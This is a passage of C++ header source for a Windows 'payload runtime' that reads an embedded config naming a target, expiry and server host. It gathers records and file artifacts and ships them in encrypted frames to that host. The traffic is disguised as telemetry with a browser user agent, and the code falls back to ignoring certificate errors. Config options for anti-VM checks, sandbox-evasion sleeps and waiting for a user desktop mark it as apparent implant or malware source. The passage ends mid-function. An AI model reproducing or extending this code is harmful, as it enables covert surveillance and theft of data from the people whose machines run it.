#pragma once
// agent_runtime.h — fixed generic v4 payload runtime (Windows, MinGW-w64)
//
// The runtime is profile-agnostic: behavior, transport and identity come from
// the AGENTCFG PE resource (MAKEINTRESOURCEW(10)). Only the encrypted envelope layout,
// crypto suite and transport codecs are fixed here.

#ifndef _WIN32
#error "agent_runtime.h only supports Windows builds (MinGW-w64)"
#endif

#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <objidl.h>
#include <gdiplus.h>
#include <tlhelp32.h>
#include <iphlpapi.h>
#include <lmcons.h>
#include <shellapi.h>
#include <vector>
#include <array>
#include <string>
#include <utility>
#include <algorithm>
#include <cstdint>
#include <cstring>
#include <cstdio>
#include <cstdlib>
#include <ctime>
#include <regex>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")

#include "agent_json.h"
#include "agent_crypto.h"
#include "agent_win.h"

namespace agentrt {

inline void dbg_log(const std::string& msg) {
    wchar_t path[MAX_PATH * 2];
    DWORD n = GetEnvironmentVariableW(L"AGENTRT_DEBUG", path, MAX_PATH * 2);
    if (n == 0 || n >= MAX_PATH * 2) return;
    std::string p = wide_to_utf8(std::wstring(path, n));
    FILE* f = NULL;
    if (fopen_s(&f, p.c_str(), "ab") == 0 && f) {
        fprintf(f, "%s\n", msg.c_str());
        fclose(f);
    }
}

// ── Config block (AGCF) ────────────────────────────────────────────────
struct TransportPolicy {
    std::string method = "POST";
    std::string path = "/api/v1/telemetry";
    std::string codec = "raw";
    std::string user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)";
    std::vector<std::pair<std::string, std::string>> headers;
    int max_retries = 3;
    int base_backoff_ms = 1000;
    int max_backoff_ms = 30000;
    bool jitter = true;
};

struct ConfigPayload {
    bool loaded = false;
    std::string payload_id;
    std::string target_label;
    long long expires_at = 0;
    std::string host;
    int port = 443;
    std::string key_id;
    std::vector<uint8_t> server_pub;
    TransportPolicy transport;
    JVal program;
};

inline ConfigPayload& config_store() {
    static ConfigPayload cfg;
    return cfg;
}

inline bool read_rcdata(const wchar_t* name, std::vector<uint8_t>& out) {
    struct Ctx { WORD lang; bool found; };
    auto collect = [](HMODULE, LPCWSTR, LPCWSTR, WORD lang, LONG_PTR lp) -> BOOL {
        Ctx* c = (Ctx*)lp;
        if (!c->found) { c->lang = lang; c->found = true; }
        return FALSE;
    };
    HRSRC h = NULL;
    Ctx ctx{0, false};
    EnumResourceLanguagesW(NULL, MAKEINTRESOURCEW(10), name, (ENUMRESLANGPROCW)collect, (LONG_PTR)&ctx);
    if (ctx.found) {
        h = FindResourceExW(NULL, MAKEINTRESOURCEW(10), name, ctx.lang);
    }
    if (!h) h = FindResourceW(NULL, name, MAKEINTRESOURCEW(10));
    if (!h) return false;
    DWORD size = SizeofResource(NULL, h);
    if (size == 0) return false;
    HGLOBAL g = LoadResource(NULL, h);
    if (!g) return false;
    const void* ptr = LockResource(g);
    if (!ptr) return false;
    out.assign((const uint8_t*)ptr, (const uint8_t*)ptr + size);
    return true;
}

// ── Deterministic TLV config parser ───────────────────────────────────
struct TLVNode {
    uint8_t tag = 0;
    const uint8_t* val = nullptr;
    size_t len = 0;
};

inline bool tlv_parse(const uint8_t* data, size_t n, std::vector<TLVNode>& out) {
    out.clear();
    size_t pos = 0;
    while (pos < n) {
        if (pos + 5 > n) return false;
        TLVNode node;
        node.tag = data[pos];
        uint32_t len = ((uint32_t)data[pos + 1] << 24) | ((uint32_t)data[pos + 2] << 16) |
                       ((uint32_t)data[pos + 3] << 8) | (uint32_t)data[pos + 4];
        pos += 5;
        if ((size_t)len > n - pos) return false;
        node.val = data + pos;
        node.len = len;
        out.push_back(node);
        pos += len;
    }
    return true;
}

inline const TLVNode* tlv_find(const std::vector<TLVNode>& nodes, uint8_t tag) {
    for (const auto& n : nodes) if (n.tag == tag) return &n;
    return nullptr;
}

inline uint16_t be16(const uint8_t* p) { return (uint16_t)(((uint16_t)p[0] << 8) | p[1]); }
inline uint32_t be32(const uint8_t* p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | p[3];
}
inline uint64_t be64(const uint8_t* p) {
    uint64_t v = 0;
    for (int i = 0; i < 8; ++i) v = (v << 8) | p[i];
    return v;
}

inline JVal jv_str(const std::string& s) { JVal v; v.type = JVal::STR; v.str = s; return v; }
inline JVal jv_num(long long n) { JVal v; v.type = JVal::NUM; v.num = std::to_string(n); return v; }
inline JVal jv_bool(bool b) { JVal v; v.type = JVal::BOOL; v.b = b; return v; }
inline JVal jv_obj() { JVal v; v.type = JVal::OBJ; return v; }
inline JVal jv_arr() { JVal v; v.type = JVal::ARR; return v; }
inline void jv_set(JVal& o, const std::string& k, const JVal& v) {
    for (auto& kv : o.obj) {
        if (kv.first == k) { kv.second = v; return; }
    }
    o.obj.push_back(std::make_pair(k, v));
}
inline void jv_push(JVal& a, const JVal& v) { a.arr.push_back(v); }

inline bool parse_json_bytes(const uint8_t* data, size_t len, JVal& out) {
    if (!data || len == 0) { out = JVal(); return false; }
    std::string s((const char*)data, len);
    return parse_json(s, out);
}

inline bool parse_condition_tlv(const uint8_t* data, size_t n, JVal& out, int depth) {
    if (depth > 16) return false;
    std::vector<TLVNode> nodes;
    if (!tlv_parse(data, n, nodes)) return false;
    out = jv_obj();
    if (const TLVNode* op = tlv_find(nodes, 0x01)) jv_set(out, "op", jv_str(std::string((const char*)op->val, op->len)));
    if (const TLVNode* ci = tlv_find(nodes, 0x04); ci && ci->len > 0 && ci->val[0] != 0) jv_set(out, "case_insensitive", jv_bool(true));
    if (const TLVNode* lhs = tlv_find(nodes, 0x02)) {
        std::vector<TLVNode> ln;
        if (!tlv_parse(lhs->val, lhs->len, ln)) return false;
        JVal lobj = jv_obj();
        if (const TLVNode* f = tlv_find(ln, 0x01)) jv_set(lobj, "field", jv_str(std::string((const char*)f->val, f->len)));
        if (const TLVNode* lit = tlv_find(ln, 0x02)) {
            JVal lv;
            if (parse_json_bytes(lit->val, lit->len, lv)) jv_set(lobj, "literal", lv);
        }
        jv_set(out, "lhs", lobj);
    }
    if (const TLVNode* rhs = tlv_find(nodes, 0x03)) {
        JVal rv;
        if (parse_json_bytes(rhs->val, rhs->len, rv)) jv_set(out, "rhs", rv);
    }
    if (const TLVNode* cn = tlv_find(nodes, 0x05)) {
        std::vector<TLVNode> items;
        if (!tlv_parse(cn->val, cn->len, items)) return false;
        JVal arr = jv_arr();
        for (const auto& item : items) {
            JVal child;
            if (!parse_condition_tlv(item.val, item.len, child, depth + 1)) return false;
            jv_push(arr, child);
        }
        jv_set(out, "nodes", arr);
    }
    return true;
}

inline bool parse_config_tlv(const uint8_t* body, size_t n, JVal& root) {
    std::vector<TLVNode> top;
    if (!tlv_parse(body, n, top)) return false;
    root = jv_obj();
    const TLVNode* pid = tlv_find(top, 0x01);
    if (!pid) return false;
    jv_set(root, "payload_id", jv_str(std::string((const char*)pid->val, pid->len)));
    if (const TLVNode* tl = tlv_find(top, 0x02)) jv_set(root, "target_label", jv_str(std::string((const char*)tl->val, tl->len)));
    if (const TLVNode* ea = tlv_find(top, 0x03); ea && ea->len == 8) jv_set(root, "expires_at", jv_num((long long)be64(ea->val)));

    if (const TLVNode* ep = tlv_find(top, 0x10)) {
        std::vector<TLVNode> en;
        if (!tlv_parse(ep->val, ep->len, en)) return false;
        JVal e = jv_obj();
        if (const TLVNode* v = tlv_find(en, 0x01)) jv_set(e, "host", jv_str(std::string((const char*)v->val, v->len)));
        if (const TLVNode* v = tlv_find(en, 0x02); v && v->len == 2) jv_set(e, "port", jv_num(be16(v->val)));
        if (const TLVNode* v = tlv_find(en, 0x03)) jv_set(e, "key_id", jv_str(std::string((const char*)v->val, v->len)));
        if (const TLVNode* v = tlv_find(en, 0x04)) jv_set(e, "server_pub_b64", jv_str(base64url_encode(v->val, v->len)));
        jv_set(root, "endpoint", e);
    }

    if (const TLVNode* tr = tlv_find(top, 0x20)) {
        std::vector<TLVNode> tn;
        if (!tlv_parse(tr->val, tr->len, tn)) return false;
        JVal t = jv_obj();
        if (const TLVNode* v = tlv_find(tn, 0x01)) jv_set(t, "method", jv_str(std::string((const char*)v->val, v->len)));
        if (const TLVNode* v = tlv_find(tn, 0x02)) jv_set(t, "path", jv_str(std::string((const char*)v->val, v->len)));
        if (const TLVNode* v = tlv_find(tn, 0x03); v && v->len == 1) {
            const char* codec = v->val[0] == 2 ? "json_b64" : (v->val[0] == 3 ? "form_b64" : "raw");
            jv_set(t, "codec", jv_str(codec));
        }
        if (const TLVNode* v = tlv_find(tn, 0x04)) jv_set(t, "user_agent", jv_str(std::string((const char*)v->val, v->len)));
        if (const TLVNode* h = tlv_find(tn, 0x05)) {
            std::vector<TLVNode> entries;
            if (!tlv_parse(h->val, h->len, entries)) return false;
            JVal hobj = jv_obj();
            for (const auto& entry : entries) {
                std::vector<TLVNode> kv;
                if (!tlv_parse(entry.val, entry.len, kv)) return false;
                const TLVNode* k = tlv_find(kv, 0x01);
                const TLVNode* v = tlv_find(kv, 0x02);
                if (k && v) jv_set(hobj, std::string((const char*)k->val, k->len), jv_str(std::string((const char*)v->val, v->len)));
            }
            jv_set(t, "headers", hobj);
        }
        if (const TLVNode* r = tlv_find(tn, 0x06)) {
            std::vector<TLVNode> rn;
            if (!tlv_parse(r->val, r->len, rn)) return false;
            JVal ro = jv_obj();
            if (const TLVNode* v = tlv_find(rn, 0x01); v && v->len == 2) jv_set(ro, "max_retries", jv_num(be16(v->val)));
            if (const TLVNode* v = tlv_find(rn, 0x02); v && v->len == 4) jv_set(ro, "base_backoff_ms", jv_num(be32(v->val)));
            if (const TLVNode* v = tlv_find(rn, 0x03); v && v->len == 4) jv_set(ro, "max_backoff_ms", jv_num(be32(v->val)));
            if (const TLVNode* v = tlv_find(rn, 0x04); v && v->len == 1) jv_set(ro, "jitter", jv_bool(v->val[0] != 0));
            jv_set(t, "response", ro);
        }
        jv_set(root, "transport", t);
    }

    JVal program = jv_obj();
    if (const TLVNode* rt = tlv_find(top, 0x30)) {
        std::vector<TLVNode> rn;
        if (!tlv_parse(rt->val, rt->len, rn)) return false;
        JVal ro = jv_obj();
        if (const TLVNode* v = tlv_find(rn, 0x01); v && v->len == 1 && v->val[0] != 0) jv_set(ro, "anti_vm", jv_bool(true));
        if (const TLVNode* v = tlv_find(rn, 0x02); v && v->len == 4 && be32(v->val) != 0) jv_set(ro, "sandbox_sleep_sec", jv_num(be32(v->val)));
        if (const TLVNode* v = tlv_find(rn, 0x03); v && v->len == 1 && v->val[0] != 0) jv_set(ro, "wait_for_desktop", jv_bool(true));
        if (const TLVNode* v = tlv_find(rn, 0x04); v && v->len == 4 && be32(v->val) != 0) jv_set(ro, "execution_timeout_sec", jv_num(be32(v->val)));
        jv_set(program, "runtime", ro);
        if (const TLVNode* v = tlv_find(rn, 0x05); v && v->len == 4) jv_set(program, "version", jv_num(be32(v->val)));
        if (const TLVNode* v = tlv_find(rn, 0x06)) jv_set(program, "client_version", jv_str(std::string((const char*)v->val, v->len)));
        if (const TLVNode* v = tlv_find(rn, 0x07)) jv_set(program, "source_mode", jv_str(std::string((const char*)v->val, v->len)));
    }

    if (const TLVNode* ms = tlv_find(top, 0x40)) {
        std::vector<TLVNode> items;
        if (!tlv_parse(ms->val, ms->len, items)) return false;
        JVal marr = jv_arr();
        for (const auto& item : items) {
            std::vector<TLVNode> mn;
            if (!tlv_parse(item.val, item.len, mn)) return false;
            JVal m = jv_obj();
            if (const TLVNode* v = tlv_find(mn, 0x01)) jv_set(m, "id", jv_str(std::string((const char*)v->val, v->len)));
            if (const TLVNode* v = tlv_find(mn, 0x02)) jv_set(m, "type", jv_str(std::string((const char*)v->val, v->len)));
            if (const TLVNode* v = tlv_find(mn, 0x03)) {
                std::vector<TLVNode> fn;
                if (!tlv_parse(v->val, v->len, fn)) return false;
                JVal fields = jv_arr();
                for (const auto& f : fn) jv_push(fields, jv_str(std::string((const char*)f.val, f.len)));
                jv_set(m, "fields", fields);
            }
            if (const TLVNode* v = tlv_find(mn, 0x04)) {
                JVal params;
                if (parse_json_bytes(v->val, v->len, params)) jv_set(m, "params", params);
            }
            jv_push(marr, m);
        }
        jv_set(program, "modules", marr);
    }

    if (const TLVNode* as = tlv_find(top, 0x50)) {
        std::vector<TLVNode> items;
        if (!tlv_parse(as->val, as->len, items)) return false;
        JVal aarr = jv_arr();
        for (const auto& item : items) {
            std::vector<TLVNode> an;
            if (!tlv_parse(item.val, item.len, an)) return false;
            JVal a = jv_obj();
            if (const TLVNode* v = tlv_find(an, 0x01)) jv_set(a, "type", jv_str(std::string((const char*)v->val, v->len)));
            if (const TLVNode* v = tlv_find(an, 0x02); v && v->len == 1) jv_set(a, "on_error", jv_str(v->val[0] == 2 ? "continue" : "abort"));
            if (const TLVNode* v = tlv_find(an, 0x03)) {
                JVal params;
                if (parse_json_bytes(v->val, v->len, params)) jv_set(a, "params", params);
            }
            if (const TLVNode* v = tlv_find(an, 0x04)) {
                JVal cond;
                if (!parse_condition_tlv(v->val, v->len, cond, 1)) return false;
                jv_set(a, "when", cond);
            }
            jv_push(aarr, a);
        }
        jv_set(program, "actions", aarr);
    }
    jv_set(root, "program", program);
    return true;
}

inline bool load_config() {
    ConfigPayload& cfg = config_store();
    if (cfg.loaded) return true;
    std::vector<uint8_t> raw;
    if (!read_rcdata(L"AGENTCFG", raw)) { dbg_log("load_config: resource missing"); return false; }
    if (raw.size() < 16) { dbg_log("load_config: resource too short"); return false; }
    if (memcmp(raw.data(), "AGCF", 4) != 0) { dbg_log("load_config: bad magic"); return false; }
    uint16_t ver = (uint16_t)((raw[4] << 8) | raw[5]);
    if (ver != 4) { dbg_log("load_config: bad version"); return false; }
    uint32_t length = ((uint32_t)raw[8] << 24) | ((uint32_t)raw[9] << 16) | ((uint32_t)raw[10] << 8) | raw[11];
    uint32_t wantCrc = ((uint32_t)raw[12] << 24) | ((uint32_t)raw[13] << 16) | ((uint32_t)raw[14] << 8) | raw[15];
    if ((size_t)length > raw.size() - 16) { dbg_log("load_config: bad length"); return false; }
    if (crc32_ieee(raw.data() + 16, length) != wantCrc) { dbg_log("load_config: bad crc"); return false; }
    JVal root;
    if (!parse_config_tlv(raw.data() + 16, length, root) || root.type != JVal::OBJ) { dbg_log("load_config: tlv parse failed"); return false; }
    const JVal* pid = root.get("payload_id");
    if (!pid || pid->type != JVal::STR) return false;
    std::vector<uint8_t> pidRaw;
    if (!hex_decode(pid->str, pidRaw) || pidRaw.size() != 16) return false;
    cfg.payload_id = pid->str;
    if (const JVal* tl = root.get("target_label"); tl && tl->type == JVal::STR) cfg.target_label = tl->str;
    if (const JVal* ea = root.get("expires_at"); ea && ea->type == JVal::NUM) cfg.expires_at = ea->as_int(0);
    const JVal* ep = root.get("endpoint");
    if (!ep || ep->type != JVal::OBJ) return false;
    cfg.host = ep->get("host") ? ep->get("host")->as_str() : "";
    cfg.port = ep->get("port") ? (int)ep->get("port")->as_int(443) : 443;
    cfg.key_id = ep->get("key_id") ? ep->get("key_id")->as_str() : "";
    std::string pubB64 = ep->get("server_pub_b64") ? ep->get("server_pub_b64")->as_str() : "";
    if (cfg.host.empty() || cfg.key_id.empty()) return false;
    if (!base64_decode_any(pubB64, cfg.server_pub) || cfg.server_pub.size() != 65) { dbg_log("load_config: bad server pub"); return false; }
    if (const JVal* tr = root.get("transport"); tr && tr->type == JVal::OBJ) {
        if (const JVal* v = tr->get("method"); v && v->type == JVal::STR && !v->str.empty()) cfg.transport.method = v->str;
        if (const JVal* v = tr->get("path"); v && v->type == JVal::STR && !v->str.empty()) cfg.transport.path = v->str;
        if (const JVal* v = tr->get("codec"); v && v->type == JVal::STR && !v->str.empty()) cfg.transport.codec = v->str;
        if (const JVal* v = tr->get("user_agent"); v && v->type == JVal::STR) cfg.transport.user_agent = v->str;
        if (const JVal* h = tr->get("headers"); h && h->type == JVal::OBJ) {
            for (const auto& kv : h->obj) cfg.transport.headers.push_back(std::make_pair(kv.first, kv.second.as_str()));
        }
        if (const JVal* r = tr->get("response"); r && r->type == JVal::OBJ) {
            if (const JVal* v = r->get("max_retries"); v && v->type == JVal::NUM) cfg.transport.max_retries = (int)v->as_int(3);
            if (const JVal* v = r->get("base_backoff_ms"); v && v->type == JVal::NUM) cfg.transport.base_backoff_ms = (int)v->as_int(1000);
            if (const JVal* v = r->get("max_backoff_ms"); v && v->type == JVal::NUM) cfg.transport.max_backoff_ms = (int)v->as_int(30000);
            if (const JVal* v = r->get("jitter"); v && v->type == JVal::BOOL) cfg.transport.jitter = v->b;
        }
    }
    const JVal* prog = root.get("program");
    if (!prog || prog->type != JVal::OBJ) return false;
    cfg.program = *prog;
    cfg.loaded = true;
    dbg_log("load_config: ok payload=" + cfg.payload_id);
    return true;
}

inline ConfigPayload& config() {
    load_config();
    return config_store();
}

// ── Records / sink ─────────────────────────────────────────────────────
struct Field {
    std::string key;
    std::string raw;
    std::string json;
    int kind = 0; // 0 string, 1 int, 2 bool
};

inline Field str_field(const std::string& key, const std::string& value) {
    Field f; f.key = key; f.raw = value; f.json = json_quote(value); f.kind = 0; return f;
}
inline Field int_field(const std::string& key, long long value) {
    Field f; f.key = key; f.raw = std::to_string(value); f.json = f.raw; f.kind = 1; return f;
}
inline Field bool_field(const std::string& key, bool value) {
    Field f; f.key = key; f.raw = value ? "true" : "false"; f.json = f.raw; f.kind = 2; return f;
}

struct Record {
    std::string module;
    std::string type;
    std::vector<Field> fields;
};

struct Artifact {
    std::string category;
    std::string name;
    std::vector<uint8_t> data;
};

struct Sink {
    std::vector<Record> records;
    std::vector<Artifact> artifacts;
    void emit(const Record& r) { records.push_back(r); }
    void attach(const std::string& category, const std::string& name, const std::vector<uint8_t>& data) {
        Artifact a; a.category = category; a.name = name; a.data = data; artifacts.push_back(a);
    }
};

inline bool want(const std::vector<std::string>& fields, const std::string& key) {
    if (fields.empty()) return true;
    for (const auto& f : fields) if (f == key) return true;
    return false;
}

inline std::string records_json(const std::vector<Record>& records) {
    std::string out = "{\"schema_version\":4,\"records\":[";
    bool firstRec = true;
    for (const auto& r : records) {
        if (!firstRec) out += ",";
        firstRec = false;
        out += "{\"module\":" + json_quote(r.module) + ",\"type\":" + json_quote(r.type) + ",\"fields\":{";
        for (size_t i = 0; i < r.fields.size(); ++i) {
            if (i) out += ",";
            out += json_quote(r.fields[i].key) + ":" + r.fields[i].json;
        }
        out += "}}";
    }
    out += "]}";
    return out;
}

inline std::string artifact_frame_body(const Artifact& a) {
    std::string body;
    std::string cat = a.category.size() > 65535 ? a.category.substr(0, 65535) : a.category;
    std::string name = a.name.size() > 65535 ? a.name.substr(0, 65535) : a.name;
    append_u16_be(body, (uint16_t)cat.size());
    body += cat;
    append_u16_be(body, (uint16_t)name.size());
    body += name;
    body.append((const char*)a.data.data(), a.data.size());
    return body;
}

// ── v4 framing & transport ─────────────────────────────────────────────
inline bool g_session_init = false;
inline uint8_t g_session_id[8];
inline uint64_t g_frame_seq = 0;
inline bool g_revoked = false;

inline void seq_init() {
    if (g_session_init) return;
    if (!rand_bytes(g_session_id, sizeof(g_session_id))) memset(g_session_id, 0, sizeof(g_session_id));
    g_frame_seq = 0;
    g_session_init = true;
}

inline bool build_wire_frame(uint8_t msg_type, const std::string& payload_id_hex,
                             const std::string& body, std::string& out) {
    const ConfigPayload& cfg = config_store();
    std::vector<uint8_t> pid;
    if (!hex_decode(payload_id_hex, pid) || pid.size() != 16) return false;
    seq_init();
    uint64_t seq = ++g_frame_seq;
    std::string inner;
    inner.reserve(39 + body.size());
    inner.push_back((char)1);
    inner.append((const char*)pid.data(), 16);
    inner.append((const char*)g_session_id, 8);
    for (int i = 0; i < 8; ++i) inner.push_back((char)((seq >> (8 * (7 - i))) & 0xFF));
    inner.push_back((char)msg_type);
    inner.push_back((char)0);
    append_u32_be(inner, (uint32_t)body.size());
    inner += body;

    uint8_t salt[16], nonce[12];
    if (!rand_bytes(salt, sizeof(salt)) || !rand_bytes(nonce, sizeof(nonce))) return false;
    uint8_t ephPub[65];
    uint8_t shared[32];
    if (!ecdh_p256_shared(cfg.server_pub.data(), ephPub, shared)) { dbg_log("frame: ecdh failed"); return false; }

    std::string header;
    header.reserve(3 + cfg.key_id.size() + 16 + 65 + 12 + 4);
    header.push_back((char)0x04);
    header.push_back((char)0x01);
    header.push_back((char)cfg.key_id.size());
    header += cfg.key_id;
    header.append((const char*)salt, sizeof(salt));
    header.append((const char*)ephPub, sizeof(ephPub));
    header.append((const char*)nonce, sizeof(nonce));
    append_u32_be(header, (uint32_t)inner.size());

    std::vector<uint8_t> info;
    const std::string prefix = "pg-env-v4";
    info.insert(info.end(), prefix.begin(), prefix.end());
    info.insert(info.end(), header.begin(), header.end());
    uint8_t session_key[32];
    if (!hkdf_sha256(shared, sizeof(shared), salt, sizeof(salt), info.data(), info.size(), session_key)) return false;
    std::vector<uint8_t> ct;
    uint8_t tag[16];
    if (!aes_gcm_encrypt(session_key, nonce, (const uint8_t*)inner.data(), inner.size(),
                         (const uint8_t*)header.data(), header.size(), ct, tag)) { dbg_log("frame: gcm failed"); return false; }
    out.clear();
    out.reserve(header.size() + ct.size() + 16);
    out += header;
    out.append((const char*)ct.data(), ct.size());
    out.append((const char*)tag, 16);
    return true;
}

inline bool encode_transport(const std::string& envelope, std::string& contentType, std::string& body) {
    const ConfigPayload& cfg = config_store();
    if (cfg.transport.codec == "json_b64") {
        contentType = "application/json";
        body = "{\"data\":\"" + base64url_encode((const uint8_t*)envelope.data(), envelope.size()) + "\"}";
        return true;
    }
    if (cfg.transport.codec == "form_b64") {
        contentType = "application/x-www-form-urlencoded";
        body = "data=" + base64url_encode((const uint8_t*)envelope.data(), envelope.size());
        return true;
    }
    contentType = "application/octet-stream";
    body = envelope;
    return true;
}

struct HttpResult {
    bool networkOk = false;
    int status = 0;
};

inline HttpResult http_post_once(const std::string& body, const std::string& contentType) {
    HttpResult res;
    const ConfigPayload& cfg = config_store();
    std::wstring host = utf8_to_wide(cfg.host);
    std::wstring method = utf8_to_wide(cfg.transport.method.empty() ? "POST" : cfg.transport.method);
    std::wstring path = utf8_to_wide(cfg.transport.path.empty() ? "/" : cfg.transport.path);
    std::wstring ua = utf8_to_wide(cfg.transport.user_agent.empty() ? "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" : cfg.transport.user_agent);
    HINTERNET session = WinHttpOpen(ua.c_str(), WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) return res;
    WinHttpSetTimeouts(session, 10000, 10000, 10000, 20000);
    HINTERNET conn = WinHttpConnect(session, host.c_str(), (INTERNET_PORT)(cfg.port > 0 ? cfg.port : 443), 0);
    if (!conn) { WinHttpCloseHandle(session); return res; }
    HINTERNET req = WinHttpOpenRequest(conn, method.c_str(), path.c_str(), NULL,
                                       WINHTTP_DEFAULT_ACCEPT_TYPES, NULL, WINHTTP_FLAG_SECURE);
    if (!req) { WinHttpCloseHandle(conn); WinHttpCloseHandle(session); return res; }
    std::wstring headers = L"Content-Type: " + utf8_to_wide(contentType) + L"\r\n";
    for (const auto& kv : cfg.transport.headers) {
        headers += utf8_to_wide(kv.first + ": " + kv.second + "\r\n");
    }
    auto sendIt = [&]() -> BOOL {
        return WinHttpSendRequest(req, headers.c_str(), (DWORD)-1L, (LPVOID)body.data(),
                                  (DWORD)body.size(), (DWORD)body.size(), 0);
    };
    BOOL ok = sendIt();
    if (!ok && GetLastError() == ERROR_WINHTTP_SECURE_FAILURE) {
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
        if (WinHttpSetOption(req, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags))) {
            ok = sendIt();
        }
    }
    if (ok) ok = WinHttpReceiveResponse(req, NULL);
    if (!ok) { dbg_log("http: send/receive failed err=" + std::to_string((long long)GetLastError())); }
    if (ok) {
        DWORD status = 0, slen = sizeof(status);
        if (WinHttpQueryHeaders(req, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                WINHTTP_HEADER_NAME_BY_INDEX, &status, &slen, WINHTTP_NO_HEADER_INDEX)) {
            res.status = (int)status;
            res.networkOk = true;
            dbg_log("http: status=" + std::to_string(res.status));
        }
    }
    WinHttpCloseHandle(req);
    WinHttpCloseHandle(conn);
    WinHttpCloseHandle(session);
    return res;
}

enum SendResult { SEND_OK = 0, SEND_FAILED = 1, SEND_REVOKED = 2 };

inline void backoff_wait(int attempt) {
    const ConfigPayload& cfg = config_store();
    long long base = cfg.transport.base_backoff_ms > 0 ? cfg.transport.base_backoff_ms : 1000;
    long long maxB = cfg.transport.max_backoff_ms > 0 ? cfg.transport.max_backoff_ms : 30000;
    long long wait = base;
    for (int i = 0; i < attempt && wait < maxB; ++i) wait *= 2;
    if (wait > maxB) wait = maxB;
    if (cfg.transport.jitter && wait > 0) {
        uint8_t r = 0;
        if (rand_bytes(&r, 1)) wait += (long long)((uint64_t)r * (uint64_t)(wait / 4) / 255ULL);
    }
    if (wait > 0) wait_ms((int)(wait > 3600000 ? 3600000 : wait));
}

inline SendResult send_frame(uint8_t msg_type, const std::string& payload_id_hex, const std::string& body) {
    if (timed_out()) return SEND_FAILED;
    const ConfigPayload& cfg = config_store();
    std::string frame;
    if (!build_wire_frame(msg_type, payload_id_hex, body, frame)) return SEND_FAILED;
    std::string ct, reqBody;
    if (!encode_transport(frame, ct, reqBody)) return SEND_FAILED;
    int attempts = (cfg.transport.max_retries < 0 ? 0 : cfg.transport.max_retries) + 1;
    if (attempts > 20) attempts = 20;
    for (int i = 0; i < attempts; ++i) {
        if (timed_out()) return SEND_FAILED;
        HttpResult r = http_post_once(reqBody, ct);
        if (r.networkOk) {
            if (r.status >= 200 && r.status < 300) return SEND_OK;
            if (r.status == 410) return SEND_REVOKED;
            if (r.status == 429 || r.status >= 500) {
                if (i + 1 < attempts) { backoff_wait(i); continue; }
                return SEND_FAILED;
            }
            return SEND_FAILED;
        }
        if (i + 1 < attempts) { backoff_wait(i); continue; }
    }
    return SEND_FAILED;
}

inline bool send_events_frame(const std::string& payload_id, const std::string& body) {
    std::string pid = payload_id.empty() ? config_store().payload_id : payload_id;
    SendResult r = send_frame(1, pid, body);
    if (r == SEND_REVOKED) g_revoked = true;
    return r == SEND_OK;
}

inline bool send_pending_artifacts(const std::string& payload_id, Sink& sink) {
    std::string pid = payload_id.empty() ? config_store().payload_id : payload_id;
    std::vector<Artifact> failed;
    bool allOk = true;
    for (const auto& a : sink.artifacts) {
        SendResult r = send_frame(2, pid, artifact_frame_body(a));
        if (r == SEND_OK) continue;
        if (r == SEND_REVOKED) g_revoked = true;
        failed.push_back(a);
        allOk = false;
        if (g_revoked) break;
    }
    sink.artifacts.swap(failed);
    return allOk;
}

// ── Conditions ─────────────────────────────────────────────────────────
inline bool parse_double_strict(const std::string& s, double& d) {
    if (s.empty()) return false;
    char* end = nullptr;
    d = strtod(s.c_str(), &end);
    if (end == s.c_str()) return false;
    while (end && *end == ' ') ++end;
    return end && *end == '\0';
}

inline bool lookup_field_val(const std::vector<Record>& records, const std::string& path, JVal& out) {
    size_t dot = path.find('.');
    if (dot == std::string::npos) return false;
    std::string inst = path.substr(0, dot), key = path.substr(dot + 1);
    for (const auto& r : records) {
        if (r.module != inst) continue;
        for (const auto& f : r.fields) {
            if (f.key != key) continue;
            if (f.kind == 1) out = jv_num(atoll(f.raw.c_str()));
            else if (f.kind == 2) out = jv_bool(f.raw == "true");
            else out = jv_str(f.raw);
            return true;
        }
    }
    if (path == "env.has_desktop") { out = jv_bool(has_desktop()); return true; }
    if (path == "env.is_admin") { out = jv_bool(is_admin()); return true; }
    if (path == "os.major") { out = jv_num(get_os_major()); return true; }
    if (path == "os.minor") { out = jv_num(get_os_minor()); return true; }
    if (path == "os.build") { out = jv_num(get_os_build()); return true; }
    if (path == "os.uptime") { out = jv_num(get_uptime_seconds()); return true; }
    return false;
}

inline bool resolve_operand_val(const JVal* v, const std::vector<Record>& records, JVal& out) {
    if (!v) return false;
    if (v->type == JVal::OBJ) {
        const JVal* f = v->get("field");
        if (f && f->type == JVal::STR) return lookup_field_val(records, f->str, out);
        const JVal* lit = v->get("literal");
        if (lit) { out = *lit; return true; }
    }
    out = *v;
    return true;
}

inline std::string ascii_lower(const std::string& s) {
    std::string out = s;
    for (char& c : out) if (c >= 'A' && c <= 'Z') c = (char)(c - 'A' + 'a');
    return out;
}

inline bool parse_i64_strict(const std::string& s, long long& out) {
    if (s.empty()) return false;
    char* end = nullptr;
    out = strtoll(s.c_str(), &end, 10);
    return end && *end == '\0';
}

inline bool values_equal_cpp(const JVal& a, const JVal& b, bool ci) {
    if (a.type != b.type) return false;
    if (a.type == JVal::STR) return ci ? ascii_lower(a.str) == ascii_lower(b.str) : a.str == b.str;
    if (a.type == JVal::BOOL) return a.b == b.b;
    if (a.type == JVal::NUM) {
        long long ai = 0, bi = 0;
        if (!parse_i64_strict(a.num, ai) || !parse_i64_strict(b.num, bi)) return false;
        return ai == bi;
    }
    return false;
}

inline bool eval_condition(const JVal& node, const std::vector<Record>& records) {
    if (node.type != JVal::OBJ) return false;
    const JVal* opv = node.get("op");
